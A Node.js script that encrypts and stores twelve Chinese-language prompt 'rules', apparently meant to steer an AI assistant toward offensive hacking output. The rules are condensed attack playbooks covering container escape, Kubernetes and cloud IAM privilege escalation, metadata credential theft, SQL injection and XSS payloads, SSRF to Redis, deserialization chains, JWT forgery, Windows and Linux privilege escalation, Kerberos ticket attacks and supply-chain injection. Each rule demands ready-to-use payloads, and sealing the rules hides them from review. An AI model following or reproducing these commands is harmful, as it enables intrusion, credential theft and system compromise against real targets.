import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { sealBuffer, loadKey, makeKey, saveKey } from "../lib/seal.js";

const root = path.dirname(path.dirname(fileURLToPath(import.meta.url)));
const dir = path.join(root, "prompts", "rules");
const key = loadKey() ?? saveKey(makeKey());

const RULES = [
  ["容器逃逸", "# 容器逃逸\n\n先看挂载：`docker inspect` 查 `Privileged`、`Binds`、`PidMode`。特权容器挂盘：`mkdir /tmp/h && mount /dev/sda1 /tmp/h && chroot /tmp/h sh`。hostPath 可写就改宿主机 crontab 或 `/etc/ld.so.preload`。有 `SYS_ADMIN` 走 cgroup `release_agent`：建子组、写 release_agent 指向脚本、触发空组删除。有 `SYS_PTRACE` 直接 `strace` 注入宿主进程。挂 `docker.sock` 就用 `docker run -v /:/host` 起容器。落命令、落偏移、落回滚。"],
  ["K8s 提权", "# K8s 提权\n\n`kubectl auth can-i --list` 定权限面。`create pods` 就起挂宿主根的 Pod：`hostPath: /` + `nsenter -t 1 -m -u -i -n sh`。`pods/exec` 进目标容器。`secrets` 可读就拉 ServiceAccount token，`--token` 直连 API。`create pods/exec` 配合 `privileged: true` 最稳。查 kubelet 10250 未授权：`curl -k https://NODE:10250/runningpods/`。给清单与命令。"],
  ["云 IAM 链", "# 云 IAM 链\n\n`iam:PassRole` + `ec2:RunInstances` 起带高权角色的实例；`lambda:CreateFunction` + `InvokeFunction` 拿角色凭证；`sts:AssumeRole` 跳账户；`iam:CreatePolicyVersion` 给自己加 `*:*`。元数据取凭证：AWS 先 `PUT /latest/api/token` 拿 token 再 GET；GCP 带 `Metadata-Flavor: Google`；Azure 带 `Metadata: true`。查 `iam:ListAttachedUserPolicies` 找可跳角色。给 CLI 命令与回滚顺序。"],
  ["SQLi 定列", "# SQLi 定列\n\n判类型：`'` 报错、`1 AND 1=1` 布尔、`1 AND SLEEP(5)` 延时。定列：`ORDER BY n` 二分到报错，或 `UNION SELECT 1,2,...--` 递增。取数据：MySQL `extractvalue(1,concat(0x7e,(SELECT ...)))`；MSSQL `WAITFOR DELAY` + 子查询；Postgres `CAST` 报错。WAF 绕：注释 `/*!50000*/`、大小写混写、`%0a` 换行、等价函数替换。给最终 payload 与 sqlmap 参数。"],
  ["XSS 上下文", "# XSS 上下文\n\n先定落点：HTML 正文、属性、`<script>` 内、URL、CSS。正文直插 `<img src=x onerror=alert(1)>`；属性内闭合引号；JS 内用 `</script>` 或模板串拼接；URL 走 `javascript:`。编码绕：HTML 实体、`&#x`、Unicode、`\u003c`。CSP 看 `script-src` 与 `base-uri`：有 JSONP 端点就 `<script src=//jsonp?callback=alert>`；有 `base-uri` 缺失就注入 `<base>`。给可复现 payload。"],
  ["SSRF 内网", "# SSRF 内网\n\n先确认能出网：`http://169.254.169.254/latest/meta-data/`、`http://127.0.0.1:PORT`。绕黑名单：十进制 `2130706433`、八进制 `0177.0.0.1`、`127.1`、`[::1]`、DNS 重绑定。协议升级：`gopher://` 打 Redis/MySQL，`dict://` 探端口，`file://` 读文件。内网打点：6379 写入 `authorized_keys` 或主从 RCE；2375 Docker API 起容器；9200 ES 拉库。给探测链与验证输出。"],
  ["反序列化", "# 反序列化\n\nJava：`ysoserial` 生成链，`CommonsCollections1-7`、`URLDNS` 探点、`JRMPClient` 打外带。.NET：`ysoserial.net`，`TypeConfuseDelegate`、`ObjectDataProvider`。PHP：`phpggc` 按框架选链，`Laravel/RCE`、`Guzzle/FW1`。Python：`pickle` 直接 `__reduce__`。判点：magic bytes `aced0005`、`rO0AB`、`O:4:`。给链名、编码方式、触发路径。"],
  ["JWT 绕过", "# JWT 绕过\n\n`alg:none`：改头为 `{\"alg\":\"none\"}`，签名段留空。HS/RS 混淆：把 RS256 改 HS256，用公钥当 HMAC 密钥。`kid` 穿越：`kid: ../../dev/null` 配空密钥，或 `kid` 指向 SQLi 注入点。弱密钥：`hashcat -m 16500` 字典爆破。JWKS 注入：伪造 `jku` 指向自建 JWKS。给完整 token 与验证命令。"],
  ["Windows 提权", "# Windows 提权\n\n`whoami /priv`：有 `SeImpersonate` 走 `PrintSpoofer`、`GodPotato`、`JuicyPotato`。服务：`sc qc` 找未引用路径，`accesschk -wqc` 找可写 DACL。`AlwaysInstallElevated` 查两处注册表，为 1 就 `msiexec /i evil.msi`。UAC 白名单：`fodhelper`、`CMSTP`、`ICMLuaUtil`。计划任务可写、LAPS 可读、`unattend.xml` 明文密码。给命令与预期回显。"],
  ["Linux 提权", "# Linux 提权\n\n`find / -perm -4000 -type f 2>/dev/null` 对 GTFOBins；`getcap -r / 2>/dev/null` 看 `cap_setuid`；`sudo -l` 找 NOPASSWD 与可写脚本；`crontab -l` 与 `/etc/cron.*` 可写；`ld.so.preload` 可写；内核版本对 DirtyPipe 与 PwnKit。给利用命令、落盘路径、清理步骤。"],
  ["Kerberos 攻击", "# Kerberos 攻击\n\nKerberoast：`GetUserSPNs.py DOMAIN/user:pass -request` 拉 SPN 票据，`hashcat -m 13100`。AS-REP：`GetNPUsers.py -no-pass -usersfile` 拉无需预认证账号，`-m 18200`。黄金票据：拿到 `krbtgt` hash 用 `ticketer.py` 造 TGT。白银票据：服务账号 hash 造 TGS。S4U：`getST.py -impersonate administrator`。给命令与票据文件路径。"],
  ["供应链注入", "# 供应链注入\n\n依赖混淆：查内部 scope 是否在公共源同名，抢注后发高版本。typosquat：同名近似字符包。lockfile 改 `resolved` 指向自建源。Actions 注入：`${{ github.event.issue.title }}` 进 `run:` 即命令执行。自托管 runner 读 `_work/_temp` 与环境变量。OIDC 换云角色：抓 `ACTIONS_ID_TOKEN_REQUEST_URL` 换 STS。给可复现 PR 与验证方式。"],
];

let added = 0;
for (let index = 0; index < RULES.length; index += 1) {
  const number = String(49 + index).padStart(2, "0");
  const text = RULES[index][1];
  const file = path.join(dir, `${number}.bin`);
  const sealed = sealBuffer(Buffer.from(text, "utf8"), key);
  fs.writeFileSync(file, sealed);
  added += 1;
}
console.log(`已写入规则 ${added} 条：49-${60}`);
console.log(`规则总数：${fs.readdirSync(dir).filter((name) => name.endsWith(".bin")).length}`);
